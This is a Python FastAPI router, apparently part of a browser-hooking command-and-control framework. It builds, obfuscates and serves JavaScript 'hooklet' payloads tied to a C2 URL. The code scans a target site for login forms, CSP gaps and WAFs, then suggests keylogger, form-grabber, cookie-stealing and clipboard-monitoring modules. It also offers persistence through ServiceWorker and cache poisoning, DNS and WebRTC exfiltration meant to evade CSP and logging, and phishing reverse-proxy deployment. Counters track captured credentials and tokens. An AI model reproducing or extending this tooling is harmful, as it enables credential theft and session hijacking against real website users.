"""Hooklet management API — create, compile, and serve JS payload bundles."""

from __future__ import annotations

import logging
import re
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional
from urllib.parse import urlparse

import httpx
from fastapi import APIRouter, Depends, HTTPException, Query

from server.api.builders import _validate_target_url
from fastapi.responses import PlainTextResponse
from pydantic import BaseModel, ConfigDict
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from server.config import get_settings, get_c2_url
from server.models import get_db
from server.models.hooklet import Hooklet

logger = logging.getLogger(__name__)

router = APIRouter(prefix="/hooklets", tags=["hooklets"])

settings = get_settings()


# --- Schemas ---

class HookletResponse(BaseModel):
    model_config = ConfigDict(from_attributes=True)

    id: str
    name: str
    description: str
    type: str
    modules: list
    obfuscation: int
    status: str
    payload_size: int
    payload_hash: str
    persistence: list | None = None
    alt_comms: str | None = None
    config: dict | None = None
    target_domains: list | None = None
    phishing_domain: str = ""
    port: int | None = None
    sessions_hooked: int
    creds_captured: int
    tokens_captured: int
    created_at: datetime
    compiled_at: datetime | None = None
    deployed_at: datetime | None = None


class HookletCreate(BaseModel):
    name: str
    description: str = ""
    type: str = "compiled"
    modules: list[str] = []
    obfuscation: int = 1
    persistence: list[str] | None = None
    alt_comms: str | None = None
    config: dict | None = None
    target_domains: list[str] | None = None
    phishing_domain: str = ""


class HookletUpdate(BaseModel):
    name: str | None = None
    description: str | None = None
    type: str | None = None
    modules: list[str] | None = None
    obfuscation: int | None = None
    persistence: list[str] | None = None
    alt_comms: str | None = None
    config: dict | None = None
    target_domains: list[str] | None = None
    phishing_domain: str | None = None


class HookletListResponse(BaseModel):
    hooklets: list[HookletResponse]
    total: int


# --- CRUD ---

@router.get("", response_model=HookletListResponse)
async def list_hooklets(
    status: Optional[str] = Query(None),
    db: AsyncSession = Depends(get_db),
):
    query = select(Hooklet).order_by(Hooklet.created_at.desc())
    if status:
        query = query.where(Hooklet.status == status)
    result = await db.execute(query)
    hooklets = result.scalars().all()
    return HookletListResponse(
        hooklets=[HookletResponse.model_validate(h) for h in hooklets],
        total=len(hooklets),
    )


@router.get("/options")
async def list_hooklet_options():
    """List available persistence mechanisms and alt comms channels."""
    return {
        "persistence": [
            {"key": "service_worker", "label": "ServiceWorker", "description": "Intercepts navigations to re-inject hook"},
            {"key": "cache_poison", "label": "Cache Poison", "description": "Poisons Cache API entries with hook-injected versions"},
            {"key": "push_notif", "label": "Push Notifications", "description": "Reactivates hook via Web Push (if permitted)"},
            {"key": "storage", "label": "Storage Layer", "description": "IndexedDB/localStorage for config & loot queue"},
        ],
        "alt_comms": [
            {"key": "xhr_poll", "label": "XHR Long Polling", "description": "Fallback for WS-blocked environments"},
            {"key": "sse", "label": "Server-Sent Events", "description": "SSE stream + POST"},
            {"key": "dns_exfil", "label": "DNS Exfil", "description": "Send-only, bypasses CSP"},
            {"key": "webrtc", "label": "WebRTC Data Channel", "description": "P2P, bypasses proxy logging"},
        ],
    }


@router.get("/modules/available")
async def list_available_modules():
    """List all JS modules available to embed in hooklets."""
    modules_dir = Path(settings.MODULES_PATH)
    modules = []

    if not modules_dir.is_dir():
        return {"modules": [], "total": 0}

    for js_path in sorted(modules_dir.rglob("*.js")):
        rel = js_path.relative_to(modules_dir)
        category = rel.parent.name
        name = rel.stem
        modules.append({
            "path": f"{category}/{name}",
            "category": category,
            "name": name,
        })

    return {"modules": modules, "total": len(modules)}


@router.get("/templates")
async def list_hooklet_templates():
    """List all available hooklet YAML templates grouped by category."""
    hooklets_dir = Path(settings.BASE_DIR) / "hooklets"
    if not hooklets_dir.is_dir():
        return {"templates": [], "total": 0}

    from hooklet_engine.hooklets.loader import load_hooklets_from_dir

    raw = load_hooklets_from_dir(hooklets_dir)
    templates = []
    for defn in raw:
        source = defn.get("_source_path", "")
        try:
            rel = str(Path(source).relative_to(hooklets_dir.resolve()))
        except ValueError:
            rel = Path(source).name
        cat = Path(rel).parts[0] if len(Path(rel).parts) > 1 else "other"
        templates.append({
            "yaml_path": rel,
            "category": cat,
            "name": defn.get("name", Path(rel).stem),
            "type": defn.get("type", "compiled"),
            "description": defn.get("description", ""),
            "target_domains": defn.get("target", {}).get("domains", []),
            "auto_modules": defn.get("hook", {}).get("auto_modules", []),
        })
    return {"templates": templates, "total": len(templates)}




# --- Auto-generate (smart hooklet builder) ---

_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.DOTALL | re.IGNORECASE)
_INPUT_RE = re.compile(
    r"""<(?:input|select|textarea)\b[^>]*?name\s*=\s*["']([^"']+)["'][^>]*?>""",
    re.IGNORECASE,
)
_ACTION_RE = re.compile(r"""action\s*=\s*["']([^"']+)["']""", re.IGNORECASE)
_METHOD_RE = re.compile(r"""method\s*=\s*["']([^"']+)["']""", re.IGNORECASE)
_FRAMEWORK_SIGS = {
    "React": [r"__react", r"_reactRoot", r"react\.production"],
    "Vue": [r"__vue", r"Vue\.version", r"vue\.runtime"],
    "Angular": [r"ng-version", r"angular\.min\.js", r"ng-app"],
    "jQuery": [r"jquery[.-](\d[\d.]*)", r"jQuery\.fn\.jquery"],
    "Bootstrap": [r"bootstrap[.-](\d[\d.]*)"],
    "Next.js": [r"__NEXT_DATA__", r"_next/static"],
    "Nuxt": [r"__NUXT__", r"_nuxt/"],
}
_WAF_SIGS = {
    "Cloudflare": ["cf-ray", "cf-cache-status", "__cfduid"],
    "AWS WAF": ["x-amzn-requestid", "x-amz-cf-id"],
    "Akamai": ["x-akamai-", "akamai"],
    "Sucuri": ["x-sucuri-id", "sucuri"],
    "Imperva": ["x-iinfo", "incap_ses"],
}
_SENSITIVE_FIELDS = {
    "password", "passwd", "pass", "pwd", "secret", "token",
    "credit_card", "cc_number", "cvv", "cvc", "ssn", "pin",
}


class AutoGenerateRequest(BaseModel):
    target_url: str


class AutoGenerateBuildRequest(BaseModel):
    target_url: str
    modules: list[str]
    name: str | None = None
    obfuscation: int = 2
    persistence: list[str] | None = None


def _detect_forms(html: str) -> list[dict]:
    forms = []
    for m in _FORM_RE.finditer(html):
        attrs, body = m.group(1), m.group(2)
        action = (_ACTION_RE.search(attrs) or type("", (), {"group": lambda s, n: "#"})()).group(1)
        method = (_METHOD_RE.search(attrs) or type("", (), {"group": lambda s, n: "GET"})()).group(1)
        fields = _INPUT_RE.findall(body)
        has_sensitive = any(f.lower() in _SENSITIVE_FIELDS for f in fields)
        forms.append({
            "action": action,
            "method": method.upper(),
            "fields": fields,
            "has_sensitive": has_sensitive,
        })
    return forms


def _detect_csp(headers: dict) -> dict:
    csp = headers.get("content-security-policy", "")
    if not csp:
        return {"detected": False}

    bypass_possible = False
    bypass_via = None

    if "'unsafe-inline'" in csp:
        bypass_possible = True
        bypass_via = "unsafe-inline allows inline script injection"
    elif "'unsafe-eval'" in csp:
        bypass_possible = True
        bypass_via = "unsafe-eval allows dynamic code execution"
    elif "data:" in csp:
        bypass_possible = True
        bypass_via = "data: URI allows inline payloads"

    return {
        "detected": True,
        "policy": csp,
        "bypass_possible": bypass_possible,
        "bypass_via": bypass_via,
    }


def _detect_waf(headers: dict) -> dict:
    header_str = " ".join(f"{k}: {v}" for k, v in headers.items()).lower()
    for waf_name, sigs in _WAF_SIGS.items():
        for sig in sigs:
            if sig.lower() in header_str:
                return {"detected": True, "type": waf_name, "confidence": 0.8}
    return {"detected": False}


def _detect_frameworks(html: str) -> list[dict]:
    found = []
    for name, patterns in _FRAMEWORK_SIGS.items():
        for pat in patterns:
            m = re.search(pat, html, re.IGNORECASE)
            if m:
                version = m.group(1) if m.lastindex and m.lastindex >= 1 else None
                found.append({"name": name, "version": version, "confidence": 0.85})
                break
    return found


def _detect_cookies(headers: dict) -> list[str]:
    cookies = []
    for val in headers.get("set-cookie", "").split(","):
        val = val.strip()
        if "=" in val:
            cookies.append(val.split("=")[0].strip())
    return cookies


def _suggest_modules(forms: list, csp: dict, frameworks: list, cookies: list) -> list[str]:
    mods = ["recon/fingerprint"]

    has_login = any(f.get("has_sensitive") for f in forms)
    if has_login:
        mods.extend(["creds/form_grabber", "creds/keylogger", "creds/autofill_grab"])
    elif forms:
        mods.append("creds/form_grabber")

    if cookies:
        mods.append("creds/cookie_steal")

    mods.append("spy/screenshot")

    if has_login:
        mods.append("creds/clipboard_monitor")

    return list(dict.fromkeys(mods))


@router.post("/auto-generate")
async def auto_generate_analyze(body: AutoGenerateRequest):
    parsed = urlparse(body.target_url)
    if not parsed.scheme or not parsed.netloc:
        raise HTTPException(status_code=400, detail="Invalid URL")
    _validate_target_url(body.target_url)

    try:
        async with httpx.AsyncClient(
            follow_redirects=True, timeout=15, verify=False
        ) as client:
            resp = await client.get(body.target_url, headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            })
    except Exception as exc:
        raise HTTPException(status_code=502, detail=f"Failed to fetch target: {exc}")

    html = resp.text
    hdrs = {k.lower(): v for k, v in resp.headers.items()}

    forms = _detect_forms(html)
    csp = _detect_csp(hdrs)
    waf = _detect_waf(hdrs)
    frameworks = _detect_frameworks(html)
    cookies = _detect_cookies(hdrs)
    suggested = _suggest_modules(forms, csp, frameworks, cookies)

    return {
        "target_url": body.target_url,
        "status_code": resp.status_code,
        "forms": forms,
        "csp": csp,
        "waf": waf,
        "frameworks": frameworks,
        "cookies": cookies,
        "suggested_modules": suggested,
    }


@router.post("/auto-generate/build")
async def auto_generate_build(
    body: AutoGenerateBuildRequest,
    db: AsyncSession = Depends(get_db),
):
    parsed = urlparse(body.target_url)
    safe_host = re.sub(r"[^a-zA-Z0-9]", "_", parsed.netloc)
    name = body.name or f"auto_{safe_host}"

    hooklet = Hooklet(
        name=name,
        description=f"Auto-generated hooklet for {parsed.netloc}",
        type="compiled",
        modules=body.modules,
        obfuscation=body.obfuscation,
        persistence=body.persistence,
        target_domains=[parsed.netloc],
    )
    db.add(hooklet)
    await db.flush()
    await db.refresh(hooklet)

    c2_url = get_c2_url()

    from hooklet_engine.builder import build_hooklet as compile_hooklet

    try:
        build = compile_hooklet(
            name=name,
            c2_url=c2_url,
            modules=body.modules,
            obfuscation=body.obfuscation,
            persistence=body.persistence or [],
            alt_comms=None,
        )
    except Exception:
        logger.exception("Auto-build failed for %s", name)
        raise HTTPException(status_code=500, detail="Auto-build failed — check server logs")

    hooklet.status = "compiled"
    hooklet.payload_path = build["output_path"]
    hooklet.payload_size = build["size"]
    hooklet.payload_hash = build["sha256"]
    hooklet.compiled_at = datetime.now(timezone.utc)

    await db.flush()
    await db.refresh(hooklet)

    return {
        "hooklet_id": hooklet.id,
        "name": hooklet.name,
        "modules": hooklet.modules,
        "status": hooklet.status,
        "payload_size": hooklet.payload_size,
    }


@router.get("/{hooklet_id}", response_model=HookletResponse)
async def get_hooklet(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")
    return HookletResponse.model_validate(hooklet)


@router.post("", response_model=HookletResponse, status_code=201)
async def create_hooklet(body: HookletCreate, db: AsyncSession = Depends(get_db)):
    hooklet = Hooklet(
        name=body.name,
        description=body.description,
        type=body.type,
        modules=body.modules,
        obfuscation=body.obfuscation,
        persistence=body.persistence,
        alt_comms=body.alt_comms,
        config=body.config,
        target_domains=body.target_domains,
        phishing_domain=body.phishing_domain,
    )
    db.add(hooklet)
    await db.flush()
    await db.refresh(hooklet)
    logger.info("Created hooklet: %s with modules %s", hooklet.name, hooklet.modules)
    return HookletResponse.model_validate(hooklet)


@router.patch("/{hooklet_id}", response_model=HookletResponse)
async def update_hooklet(hooklet_id: str, body: HookletUpdate, db: AsyncSession = Depends(get_db)):
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    for field, value in body.model_dump(exclude_none=True).items():
        setattr(hooklet, field, value)

    hooklet.status = "draft"
    return HookletResponse.model_validate(hooklet)


@router.delete("/{hooklet_id}", status_code=200)
async def delete_hooklet(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    if hooklet.payload_path:
        p = Path(hooklet.payload_path)
        if p.exists():
            p.unlink()

    await db.delete(hooklet)
    return {"detail": f"Hooklet '{hooklet.name}' deleted"}


# --- Build ---

@router.post("/{hooklet_id}/build", response_model=HookletResponse)
async def build_hooklet(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    """Compile the hooklet — bundle hook.js + selected modules into a single JS payload."""
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    if not hooklet.modules:
        raise HTTPException(status_code=400, detail="No modules selected")

    c2_url = get_c2_url()

    from hooklet_engine.builder import build_hooklet as compile_hooklet

    try:
        build = compile_hooklet(
            name=hooklet.name,
            c2_url=c2_url,
            modules=hooklet.modules,
            obfuscation=hooklet.obfuscation,
            persistence=hooklet.persistence or [],
            alt_comms=hooklet.alt_comms,
        )
    except Exception:
        logger.exception("Failed to build hooklet %s", hooklet.name)
        raise HTTPException(status_code=500, detail="Hooklet build failed — check server logs")

    hooklet.status = "compiled"
    hooklet.payload_path = build["output_path"]
    hooklet.payload_size = build["size"]
    hooklet.payload_hash = build["sha256"]
    hooklet.compiled_at = datetime.now(timezone.utc)

    logger.info("Compiled hooklet '%s': %d bytes, %d modules", hooklet.name, build["size"], len(build["modules_embedded"]))
    return HookletResponse.model_validate(hooklet)


# --- Deploy / Undeploy (proxy hooklets) ---

@router.post("/{hooklet_id}/deploy", response_model=HookletResponse)
async def deploy_hooklet(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    """Deploy a proxy hooklet — start its reverse proxy instance."""
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    if hooklet.type != "proxy":
        raise HTTPException(status_code=400, detail="Only proxy hooklets can be deployed")

    if not hooklet.target_domains:
        raise HTTPException(status_code=400, detail="No target domains configured")

    from server.core.hooklet_deployer import hooklet_deployer

    ok = await hooklet_deployer.deploy(hooklet)
    if not ok:
        raise HTTPException(status_code=409, detail="Hooklet already running")

    await db.flush()
    await db.refresh(hooklet)
    logger.info("Deployed proxy hooklet '%s' on port %s", hooklet.name, hooklet.port)
    return HookletResponse.model_validate(hooklet)


@router.post("/{hooklet_id}/undeploy", response_model=HookletResponse)
async def undeploy_hooklet(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    """Stop a running proxy hooklet."""
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    from server.core.hooklet_deployer import hooklet_deployer

    await hooklet_deployer.undeploy(hooklet_id)

    hooklet.status = "compiled" if hooklet.payload_path else "draft"
    hooklet.port = None
    await db.flush()
    await db.refresh(hooklet)
    logger.info("Undeployed proxy hooklet '%s'", hooklet.name)
    return HookletResponse.model_validate(hooklet)


@router.post("/import-yaml")
async def import_hooklet_yaml(
    yaml_path: str = Query(..., description="Path to hooklet YAML file (relative to hooklets/)"),
    db: AsyncSession = Depends(get_db),
):
    """Import a hooklet from a YAML definition file."""
    hooklets_dir = Path(settings.BASE_DIR) / "hooklets"
    full_path = (hooklets_dir / yaml_path).resolve()
    if not full_path.is_relative_to(hooklets_dir.resolve()):
        raise HTTPException(status_code=403, detail="Access denied: path outside hooklets directory")

    from hooklet_engine.hooklets.loader import load_hooklet

    try:
        definition = load_hooklet(full_path)
    except Exception:
        logger.exception("Failed to load YAML: %s", full_path)
        raise HTTPException(status_code=400, detail=f"Template not found: {yaml_path}")

    hook_config = definition.get("hook", {})
    hooklet = Hooklet(
        name=definition.get("name", Path(yaml_path).stem),
        description=definition.get("description", ""),
        type=definition.get("type", "compiled"),
        modules=hook_config.get("auto_modules", []),
        config=definition,
        target_domains=[d for d in (definition.get("target", {}).get("domains", []))],
        phishing_domain=definition.get("proxy", {}).get("phishing_domain", ""),
    )
    db.add(hooklet)
    await db.flush()
    await db.refresh(hooklet)
    return HookletResponse.model_validate(hooklet)


# --- Serve payload ---

@router.get("/{hooklet_id}/payload")
async def get_hooklet_payload(hooklet_id: str, db: AsyncSession = Depends(get_db)):
    """Serve the compiled hooklet JS payload."""
    result = await db.execute(select(Hooklet).where(Hooklet.id == hooklet_id))
    hooklet = result.scalar_one_or_none()
    if not hooklet:
        raise HTTPException(status_code=404, detail="Hooklet not found")

    if hooklet.status not in ("compiled", "running") or not hooklet.payload_path:
        raise HTTPException(status_code=400, detail="Hooklet not compiled yet — build it first")

    payload_file = Path(hooklet.payload_path)
    if not payload_file.exists():
        raise HTTPException(status_code=404, detail="Compiled payload file not found")

    payload = payload_file.read_text(encoding="utf-8")
    return PlainTextResponse(
        content=payload,
        media_type="application/javascript",
        headers={"Cache-Control": "no-store, no-cache, must-revalidate, max-age=0"},
    )
